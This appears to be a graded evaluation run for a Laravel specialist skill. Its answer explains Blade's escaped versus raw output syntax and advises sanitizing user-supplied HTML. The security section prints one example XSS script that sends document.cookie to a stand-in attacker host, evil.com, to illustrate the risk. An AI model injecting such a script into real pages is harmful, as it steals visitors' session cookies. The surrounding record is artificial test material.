<!-- after / laravel-specialist / laravel-specialist-4-blade-displaying-html / run 2 -->

**Duration**: 20.8s
**Strict pass**: true
**Timed out**: false
**Failure reason**: n/a

---
## Displaying Raw HTML in Laravel Blade

The difference comes down to escaping.

**`{{ $text }}` escapes HTML entities** before output. Blade compiles this to `<?php echo e($text); ?>`, where `e()` runs `htmlspecialchars()` under the hood. That's why you see literal `<p>` tags instead of rendered markup — it's XSS protection working as intended.

**`{!! $text !!}` outputs raw, unescaped HTML.** Use this when you trust the content and need the browser to interpret it as markup:

```blade
{!! $text !!}
```

That single change will render your `<strong>` and `<img>` tags correctly.

---

### When to use each

| Syntax | Escapes HTML | Use when |
|--------|-------------|----------|
| `{{ $value }}` | Yes | User-supplied input, anything you don't fully control |
| `{!! $value !!}` | No | HTML you generated yourself, or content already sanitized server-side |

---

### Security implications

`{!! !!}` on untrusted input is a direct XSS vector. If `$text` came from a user and contained:

```html
<script>document.location='https://evil.com/?c='+document.cookie</script>
```

...that script would execute in every visitor's browser.

If you need to render user-supplied HTML (e.g. from a WYSIWYG editor), sanitize it first with a library like [HTML Purifier](http://htmlpurifier.org/) or the `mews/purifier` Laravel package before passing it to `{!! !!}`.

**Rule of thumb:** default to `{{ }}` everywhere, and reach for `{!! !!}` only when you can trace the string back to a source you control.